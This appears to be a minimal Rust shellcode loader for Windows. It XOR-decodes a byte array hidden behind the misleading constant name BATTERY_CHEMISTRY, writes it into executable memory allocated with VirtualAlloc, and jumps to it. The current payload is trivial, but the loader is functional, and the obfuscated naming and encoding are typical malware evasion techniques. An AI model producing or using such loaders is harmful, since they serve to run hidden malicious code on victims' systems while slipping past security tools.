use std::{ptr, mem, thread, time::Duration};
use windows_sys::Win32::System::Memory::{VirtualAlloc, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE};
const BATTERY_CHEMISTRY: [u16; 1] = [0x03e9];
unsafe fn load() {
    let payload: Vec<u8> = BATTERY_CHEMISTRY.iter().map(|v| (*v as u8) ^ 0x2a).collect();
    let region = VirtualAlloc(ptr::null(), payload.len(), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if region.is_null() { return; }
    ptr::copy_nonoverlapping(payload.as_ptr(), region as *mut u8, payload.len());
    let entry: unsafe extern "system" fn() = mem::transmute(region);
    entry();
}
fn main() { unsafe { load(); } }
